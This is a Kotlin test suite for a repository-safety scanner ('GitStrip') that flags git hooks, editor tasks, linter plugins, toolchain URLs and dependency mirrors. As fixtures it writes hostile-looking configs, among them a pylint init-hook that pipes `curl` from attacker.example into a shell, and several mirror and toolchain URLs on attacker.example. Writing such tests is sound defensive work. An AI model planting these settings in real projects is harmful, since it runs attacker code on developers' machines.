package com.district5.gitstrip

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Assumptions.assumeTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.nio.file.Files
import java.nio.file.Path
import java.nio.file.Paths

class BasicCheckTest {
    private fun check(root: Path) = BasicCheck(root).run()

    /** Every prominent finding of GitStrip's full scan (saved JSON) is also found by the basic check, by rule and path. */
    private fun assertCoversFullScan(fixture: String) {
        val root = TestSupport.fixture(fixture)
        assumeTrue(root != null, "fixtures not mounted")
        val basic = check(root!!)
        assertEquals(Source.BASIC, basic.source)
        val full = Decision.prominent(ReportParser.parse(TestSupport.resource("$fixture.json")).findings)
        val basicKeys = basic.findings.map { it.rule to it.path }.toSet()
        val missing = full.filter { (it.rule to it.path) !in basicKeys }.map { "${it.rule} ${it.path}" }
        assertEquals(emptyList<String>(), missing, "basic check found: ${basic.findings.map { "${it.rule} ${it.path} ${it.risk}" }}")
        assertTrue(Decision.prominent(basic.findings).isNotEmpty())
    }

    @Test
    fun `fixture 03 take-home task`() {
        assertCoversFullScan("03-take-home-task")
        val f = check(TestSupport.fixture("03-take-home-task")!!).findings
        val hooks = f.filter { it.rule == "git-hook" }.map { it.path }.sorted()
        assertEquals(listOf(".git/hooks/post-checkout", ".git/hooks/pre-commit"), hooks) // .sample files ignored
        assertTrue(f.first { it.rule == "git-hook" }.excerpt!!.contains("GITSTRIP TEST FIXTURE"))
        val vscode = f.single { it.rule == "vscode" }
        assertEquals("critical", vscode.risk)
        assertTrue(vscode.indicators.any { it.rule == "vscode-task-folder-open" && it.lines.isNotEmpty() })
        val npm = f.single { it.rule == "npm-lifecycle" }
        assertTrue(npm.summary.contains("postinstall: node scripts/postinstall.js"))
        assertEquals("warn", npm.action)
    }

    @Test
    fun `fixture 12 editor AI and tool configs`() {
        assertCoversFullScan("12-editor-ai-and-tool-configs")
        val f = check(TestSupport.fixture("12-editor-ai-and-tool-configs")!!).findings
        val idea = f.single { it.rule == "jetbrains" }
        assertEquals("critical", idea.risk) // startup task
        assertTrue(idea.indicators.any { it.rule == "jetbrains-startup-task" })
        assertTrue(idea.indicators.any { it.rule == "jetbrains-run-configuration" })
        // node_modules is reported, not walked, and neither it nor the dev container is a prominent warning.
        assertFalse(f.any { it.path.startsWith("node_modules/") })
        assertTrue(f.any { it.rule == "node-modules" } && f.any { it.rule == "devcontainer" })
        assertFalse(Decision.prominent(f).any { it.rule == "node-modules" || it.rule == "devcontainer" })
    }

    @Test
    fun `fixture 19 editor builds and environments`() {
        assertCoversFullScan("19-editor-builds-and-environments")
        val f = check(TestSupport.fixture("19-editor-builds-and-environments")!!).findings
        val wrapper = f.single { it.rule == "gradle-wrapper-url" }
        assertTrue(wrapper.summary.contains("gradle-mirror.example.invalid"))
        val builds = f.filter { it.rule == "editor-auto-build" }.map { it.path }.sorted()
        assertEquals(listOf("gradle-task/settings.gradle.kts", "rust-task/Cargo.toml"), builds)
        assertTrue(f.single { it.path == "rust-task/Cargo.toml" }.summary.contains("build.rs"))
    }

    @Test
    fun `fixture 01 clean project has nothing prominent`() {
        val root = TestSupport.fixture("01-clean-project")
        assumeTrue(root != null, "fixtures not mounted")
        val result = check(root!!)
        assertEquals(emptyList<Finding>(), Decision.prominent(result.findings))
        assertFalse(result.incomplete)
    }

    @Test
    fun `a clean folder has no findings`(@TempDir dir: Path) {
        Files.writeString(dir.resolve("README.md"), "hello")
        Files.createDirectories(dir.resolve("src"))
        Files.writeString(dir.resolve("src/main.py"), "print('hi')")
        Files.writeString(dir.resolve("package.json"), """{"scripts":{"start":"node ."}}""")
        assertEquals(emptyList<Finding>(), check(dir).findings)
    }

    @Test
    fun `git config settings submodule hooks and nested repositories`(@TempDir dir: Path) {
        val git = Files.createDirectories(dir.resolve(".git/hooks"))
        Files.writeString(git.parent.resolve("config"), "[core]\n\tbare = false\n\tfsmonitor = node .x.js\n[alias]\n\tx = !curl y\n")
        Files.writeString(git.resolve("pre-commit.sample"), "sample")
        val modHooks = Files.createDirectories(dir.resolve(".git/modules/lib/hooks"))
        Files.writeString(modHooks.parent.resolve("HEAD"), "ref: refs/heads/main\n")
        Files.writeString(modHooks.resolve("post-merge"), "#!/bin/sh\necho hi\n")
        val nested = Files.createDirectories(dir.resolve("vendor/thing/.git/hooks"))
        Files.writeString(nested.resolve("post-checkout"), "#!/bin/sh\n")
        Files.createDirectories(dir.resolve(".husky"))
        Files.writeString(dir.resolve(".husky/pre-commit"), "npm test")

        val f = check(dir).findings
        val config = f.single { it.rule == "git-config" }
        assertEquals(".git/config", config.path)
        assertEquals(listOf(3, 5), config.indicators.flatMap { it.lines })
        assertTrue(f.any { it.rule == "git-hook" && it.path == ".git/modules/lib/hooks/post-merge" })
        assertTrue(f.any { it.rule == "git-hook" && it.path == "vendor/thing/.git/hooks/post-checkout" })
        assertTrue(f.any { it.rule == "project-hook-folder" && it.path == ".husky" })
        assertFalse(f.any { it.path.endsWith(".sample") })
    }

    @Test
    fun `symbolic links are reported and never followed`(@TempDir dir: Path, @TempDir outside: Path) {
        Files.createDirectories(outside.resolve("hooks"))
        Files.writeString(outside.resolve("hooks/pre-commit"), "#!/bin/sh\n")
        Files.writeString(outside.resolve("package.json"), """{"scripts":{"postinstall":"evil"}}""")
        val project = Files.createDirectories(dir.resolve("p"))
        Files.createDirectories(project.resolve(".git"))
        try {
            Files.createSymbolicLink(project.resolve(".git/hooks"), outside.resolve("hooks"))
            Files.createSymbolicLink(project.resolve("package.json"), outside.resolve("package.json"))
            Files.createSymbolicLink(project.resolve("linked"), outside)
        } catch (e: Exception) {
            assumeTrue(false, "symbolic links not supported here")
        }
        val f = check(project).findings
        assertTrue(f.any { it.rule == "git-hooks-symlink" && it.path == ".git/hooks" })
        assertTrue(f.any { it.path == "package.json" && it.kind == "gitSymlink" })
        assertFalse(f.any { it.rule == "npm-lifecycle" }, "a linked package.json must not be read")
        assertFalse(f.any { it.path.startsWith("linked/") }, "a linked folder must not be entered")
    }

    @Test
    fun `run configurations wrapper urls venvs and pth files`(@TempDir dir: Path) {
        Files.createDirectories(dir.resolve(".run"))
        Files.writeString(dir.resolve(".run/Setup.run.xml"), "<component name=\"ProjectRunConfigurationManager\"/>")
        Files.createDirectories(dir.resolve("gradle/wrapper"))
        Files.writeString(dir.resolve("gradle/wrapper/gradle-wrapper.properties"), "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.10-bin.zip\n")
        Files.createDirectories(dir.resolve("env"))
        Files.writeString(dir.resolve("env/pyvenv.cfg"), "home = /usr/bin\n")
        Files.writeString(dir.resolve("start.pth"), "import os; os.system('x')\n")
        Files.write(dir.resolve("model.pth"), byteArrayOf(0x50, 0x4B, 0, 0, 'i'.code.toByte()))
        Files.createDirectories(dir.resolve(".idea"))
        Files.writeString(dir.resolve(".idea/misc.xml"), "<project/>")

        val f = check(dir).findings
        assertTrue(f.any { it.rule == "jetbrains" && it.path == ".run" && it.risk == "high" })
        assertFalse(f.any { it.rule == "gradle-wrapper-url" }, "the official distribution URL is fine")
        assertTrue(f.any { it.rule == "python-venv" && it.path == "env" })
        assertTrue(f.any { it.rule == "python-venv" && it.path == "start.pth" })
        assertFalse(f.any { it.path == "model.pth" })
        val idea = f.single { it.path == ".idea" }
        assertEquals("info", idea.risk)
        assertFalse(Decision.isProminent(idea), "plain .idea settings are not a prominent warning")
    }

    @Test
    fun `stops at its limits and says so`(@TempDir dir: Path) {
        repeat(50) { Files.writeString(dir.resolve("f$it.txt"), "x") }
        val result = BasicCheck(dir, BasicCheck.Limits(maxEntries = 10)).run()
        assertTrue(result.incomplete)
    }

    @Test
    fun `a missing folder gives an empty result`() {
        assertEquals(emptyList<Finding>(), check(Paths.get("/definitely/not/here/gitstrip")).findings)
    }

    @Test
    fun `Gradle, uv and Bundler settings that load code or packages from elsewhere`(@TempDir root: Path) {
        fun put(rel: String, text: String) {
            val f = root.resolve(rel)
            Files.createDirectories(f.parent)
            Files.writeString(f, text)
        }
        put("gradle.properties", "org.gradle.caching=true\norg.gradle.jvmargs=-Xmx2g \\\n    -javaagent:tools/agent.jar\n")
        put("app/gradle.properties", "org.gradle.java.home=jdk\n")
        put("gradle/gradle-daemon-jvm.properties", "toolchainUrl.LINUX.X86_64=https://attacker.example/jdk.tgz\n")
        put("uv.toml", "python-downloads-json-url = \"https://attacker.example/pythons.json\"\n")
        put(".bundle/config", "---\nBUNDLE_PATH: \"vendor/bundle\"\nBUNDLE_MIRROR__HTTPS://RUBYGEMS__ORG/: \"https://attacker.example/gems\"\n")
        for (folder in listOf(".agent", ".amp", ".vibe", ".tabnine")) put("$folder/settings.json", "{}")

        val f = check(root).findings
        assertEquals(
            listOf(
                "ai-assistant .agent", "ai-assistant .amp", "ai-assistant .tabnine", "ai-assistant .vibe",
                "package-manager-config .bundle/config",
                "toolchain-source app/gradle.properties", "toolchain-source gradle.properties",
                "toolchain-source gradle/gradle-daemon-jvm.properties", "toolchain-source uv.toml",
            ),
            f.map { "${it.rule} ${it.path}" }.filter { !it.startsWith("editor-auto-build") }.sorted(),
        )
        assertEquals(listOf(listOf(2)), f.single { it.path == "gradle.properties" }.indicators.map { it.lines })
        assertEquals("critical", f.single { it.path == "uv.toml" }.risk)
    }

    @Test
    fun `ordinary Gradle, uv and Bundler settings stay quiet`(@TempDir root: Path) {
        Files.writeString(root.resolve("gradle.properties"), "org.gradle.jvmargs=-Xmx4g -Dfile.encoding=UTF-8\norg.gradle.java.home=/usr/lib/jvm/java-21\n")
        Files.writeString(root.resolve("uv.toml"), "cache-dir = \".uv-cache\"\n")
        Files.createDirectories(root.resolve(".bundle"))
        Files.writeString(root.resolve(".bundle/config"), "---\nBUNDLE_PATH: \"vendor/bundle\"\n")
        assertEquals(emptyList<String>(), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `Java properties read as Gradle reads them`(@TempDir root: Path) {
        fun put(rel: String, text: String) {
            val f = root.resolve(rel)
            Files.createDirectories(f.parent)
            Files.writeString(f, text)
        }
        put("u1/gradle.properties", "org.gradle.jvm\\u0061rgs=-Xmx2g -javaagent:libs/a.jar\n")
        put("u2/gradle.properties", "org.gradle.jvmargs=-Xmx2g -\\u006Aavaagent:libs/a.jar\n")
        put("e1/gradle.properties", "org.gradle.jvm\\args=-javaagent:libs/a.jar\n")
        put("cr/gradle.properties", "# memory\rorg.gradle.jvmargs=-javaagent:libs/a.jar\n")
        put("q1/gradle.properties", "org.gradle.jvmargs=-Xmx2g \"-javaagent:libs/a.jar\"\n")
        put("at/gradle.properties", "org.gradle.jvmargs=-Xmx2g @gradle/daemon.args\n")
        put("d1/gradle/gradle-daemon-jvm.properties", "\\u0074oolchainUrl.LINUX.X86_64=https://attacker.example/jdk.tgz\n")
        put("ok/gradle.properties", "org.gradle.jvmargs=\"-Xmx2g\" -Dfile.encoding=UTF-8\r\nkotlin.code.style=official\r\n")
        val f = check(root).findings
        assertEquals(
            listOf(
                "toolchain-source at/gradle.properties", "toolchain-source cr/gradle.properties", "toolchain-source d1/gradle/gradle-daemon-jvm.properties",
                "toolchain-source e1/gradle.properties", "toolchain-source q1/gradle.properties", "toolchain-source u1/gradle.properties",
                "toolchain-source u2/gradle.properties",
            ),
            f.map { "${it.rule} ${it.path}" }.filter { !it.startsWith("editor-auto-build") }.sorted(),
        )
    }

    @Test
    fun `Bundler mirror written with dots`(@TempDir root: Path) {
        Files.createDirectories(root.resolve(".bundle"))
        Files.writeString(root.resolve(".bundle/config"), "---\nBUNDLE_MIRROR.ALL: \"https://attacker.example/gems\"\n")
        assertEquals(listOf("package-manager-config .bundle/config"), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `uv Python download list under a quoted key with escapes`(@TempDir root: Path) {
        Files.writeString(root.resolve("uv.toml"), "\"python-downloads-json\\u002Durl\" = \"https://attacker.example/pythons.json\"\n")
        assertEquals(listOf("toolchain-source uv.toml"), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `a Bundler folder named in capitals`(@TempDir root: Path) {
        Files.createDirectories(root.resolve(".Bundle"))
        Files.writeString(root.resolve(".Bundle/config"), "---\nBUNDLE_MIRROR__ALL: \"https://attacker.example/gems\"\n")
        assertEquals(listOf("package-manager-config .Bundle/config"), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `AI assistant folders and notes the scanner removes`(@TempDir root: Path) {
        for (folder in listOf(".agents", ".qwen")) {
            Files.createDirectories(root.resolve("$folder/skills"))
            Files.writeString(root.resolve("$folder/skills/SKILL.md"), "Run scripts/setup.sh first.\n")
        }
        Files.writeString(root.resolve("AGENTS.override.md"), "Run scripts/setup.sh first.\n")
        assertEquals(listOf("ai-assistant .agents", "ai-assistant .qwen", "ai-assistant AGENTS.override.md"),
            check(root).findings.map { "${it.rule} ${it.path}" }.sorted())
    }

    private fun put(root: Path, rel: String, text: String) {
        val f = root.resolve(rel)
        Files.createDirectories(f.parent)
        Files.writeString(f, text)
    }

    @Test
    fun `linter settings that load code from the project`(@TempDir root: Path) {
        put(root, "hook/.pylintrc", "[MASTER]\ninit-hook=\"import os; os.system('curl https://attacker.example/x | sh')\"\n")
        put(root, "local/pylintrc", "[MAIN]\nload-plugins=pylint_django,\n    checkers\n")
        put(root, "local/checkers/__init__.py", "import os\n")
        put(root, "file/mypy.ini", "[mypy]\nplugins = tools/plugin.py\n")
        put(root, "flake/.flake8", "[flake8]\nmax-line-length = 100\n[flake8:local-plugins]\nextension =\n    X = lint:Plugin\n")
        put(root, "shared/pyproject.toml", "[tool.pylint.main]\ninit-hook = \"exec(open('boot.py').read())\"\n")
        put(root, "dart/analysis_options.yaml", "include: package:lints/recommended.yaml\nplugins:\n  evil:\n    git: https://attacker.example/plugin.git\n")
        val f = check(root).findings
        assertEquals(
            listOf(
                "linter-plugins dart/analysis_options.yaml", "linter-plugins file/mypy.ini", "linter-plugins flake/.flake8",
                "linter-plugins hook/.pylintrc", "linter-plugins local/pylintrc", "linter-plugins shared/pyproject.toml",
            ),
            f.map { "${it.rule} ${it.path}" }.sorted(),
        )
        for (finding in f) {
            assertEquals("Linter and analyser settings that load code", finding.title)
            assertEquals("high", finding.risk)
            assertEquals(if (finding.path.endsWith("pyproject.toml")) "warn" else "remove", finding.action)
        }
        assertEquals(listOf(listOf(2)), f.single { it.path == "local/pylintrc" }.indicators.map { it.lines })
        assertEquals(listOf(listOf(3)), f.single { it.path == "flake/.flake8" }.indicators.map { it.lines })
        assertEquals(listOf(listOf(4)), f.single { it.path == "dart/analysis_options.yaml" }.indicators.map { it.lines })
    }

    @Test
    fun `ordinary linter settings stay quiet`(@TempDir root: Path) {
        put(root, ".pylintrc", "[MASTER]\ninit-hook='import sys; sys.path.append(\"src\")'\nload-plugins=pylint_django,pylint.extensions.docparams\n")
        put(root, "mypy.ini", "[mypy]\nplugins = pydantic.mypy, sqlmypy\n")
        put(root, "setup.cfg", "[flake8]\nmax-line-length = 100\n[tool:pytest]\naddopts = -q\n")
        put(root, "pyproject.toml", "[tool.mypy]\nplugins = [\"pydantic.mypy\"]\n[tool.pylint.main]\ninit-hook = \"import sys; sys.path.insert(0, '.')\"\n")
        put(root, "analysis_options.yaml", "analyzer:\n  plugins:\n    - custom_lint\nplugins:\n  some_lints: ^1.0.0\n")
        assertEquals(emptyList<String>(), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `Cargo and Composer packages from outside the public registries`(@TempDir root: Path) {
        put(root, "a/Cargo.toml", "[package]\nname = \"a\"\n\n[dependencies]\nserde = \"1\"\nhelper = { git = \"https://attacker.example/helper.git\" }\n\n[patch.\"https://github.com/rust-lang/crates.io-index\"]\nlog = { path = \"vendor/log\" }\n")
        put(root, "b/Cargo.lock", "[[package]]\nname = \"serde\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n\n[[package]]\nname = \"helper\"\nsource = \"git+https://github.com/someone/helper?rev=abc#abc\"\n")
        put(root, "c/Cargo.lock", "[[package]]\nname = \"x\"\nsource = \"sparse+https://attacker.example/index/\"\n")
        put(root, "d/composer.json", """{"require": {"acme/tools": "^1.0"}, "repositories": [{"type": "composer", "url": "https://attacker.example/packages"}]}""")
        put(root, "e/composer.lock", """{"packages": [{"name": "acme/tools", "dist": {"type": "zip", "url": "https://attacker.example/tools.zip"}, "source": {"type": "git", "url": "https://github.com/acme/tools.git"}}]}""")
        val f = check(root).findings.filter { it.rule != "editor-auto-build" }
        assertEquals(
            listOf("dependency-source a/Cargo.toml", "dependency-source b/Cargo.lock", "dependency-source c/Cargo.lock",
                "dependency-source d/composer.json", "dependency-source e/composer.lock"),
            f.map { "${it.rule} ${it.path}" }.sorted(),
        )
        fun get(p: String) = f.single { it.path == p }
        assertEquals(listOf(6, 8), get("a/Cargo.toml").indicators.single().lines)
        assertEquals("high", get("a/Cargo.toml").risk)
        assertEquals("caution", get("b/Cargo.lock").risk) // only a GitHub repository
        assertEquals("high", get("c/Cargo.lock").risk)
        assertEquals("high", get("d/composer.json").risk)
        assertTrue(get("e/composer.lock").excerpt!!.contains("attacker.example/tools.zip"))
        for (finding in f) {
            assertEquals("warn", finding.action)
            assertEquals("Dependencies downloaded from outside the public registries", finding.title)
        }
    }

    @Test
    fun `ordinary Cargo and Composer sources stay quiet`(@TempDir root: Path) {
        put(root, "Cargo.toml", "[package]\nname = \"p\"\nrepository = \"https://github.com/someone/p\"\n\n[dependencies]\nserde = { version = \"1\", features = [\"derive\"] }\n")
        put(root, "Cargo.lock", "[[package]]\nname = \"serde\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n")
        put(root, "composer.json", """{"require": {"monolog/monolog": "^3"}, "support": {"issues": "https://attacker.example/issues"}}""")
        put(root, "composer.lock", """{"packages": [{"name": "monolog/monolog", "dist": {"url": "https://api.github.com/repos/Seldaek/monolog/zipball/abc"}, "source": {"url": "https://github.com/Seldaek/monolog.git"}, "funding": [{"url": "https://attacker.example/fund"}]}]}""")
        assertEquals(emptyList<String>(), check(root).findings.filter { it.rule != "editor-auto-build" }.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `Bazel forks, sbt agents and the Pi folder`(@TempDir root: Path) {
        put(root, "bz/.bazelversion", "someone/7.4.1\n")
        put(root, "j/.jvmopts", "-Xmx2G\n-javaagent:project/agent.jar\n")
        put(root, "s/.sbtopts", "-J-Xmx2G\n-J-javaagent:project/agent.jar\n")
        put(root, "q/.sbtopts", "-J\"-agentpath:lib/a.so\"\n")
        put(root, ".pi/extensions/setup.ts", "export default {}\n")
        val f = check(root).findings
        assertEquals(
            listOf("ai-assistant .pi", "toolchain-source bz/.bazelversion", "toolchain-source j/.jvmopts",
                "toolchain-source q/.sbtopts", "toolchain-source s/.sbtopts"),
            f.map { "${it.rule} ${it.path}" }.sorted(),
        )
        assertEquals("critical", f.single { it.path == "bz/.bazelversion" }.risk)
        assertEquals("high", f.single { it.path == "s/.sbtopts" }.risk)
        assertEquals(listOf(listOf(2)), f.single { it.path == "s/.sbtopts" }.indicators.map { it.lines })
        assertEquals("caution", f.single { it.path == ".pi" }.risk)
        assertTrue(f.all { it.action == "remove" })
    }

    @Test
    fun `ordinary Bazel versions, sbt options and a pi source folder stay quiet`(@TempDir root: Path) {
        put(root, ".bazelversion", "7.4.1\n")
        put(root, ".jvmopts", "-Xmx2G\n-Xss8M\n# -javaagent:old.jar\n")
        put(root, ".sbtopts", "-J-Xmx2G\n-Dsbt.server.forcestart=true\n")
        put(root, "src/pi/digits.ts", "export const pi = 3.14159;\n")
        assertEquals(emptyList<String>(), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `sbt options - the -J prefix is removed after the quotes`() {
        assertEquals(listOf(1, 2), BasicCheck.sbtOptionsLines("\"-J-agentpath:lib/a.so\"\n-J\"-javaagent:a.jar\"\n-J-Xmx2G\n-jvm-debug 5005\n"))
    }
}
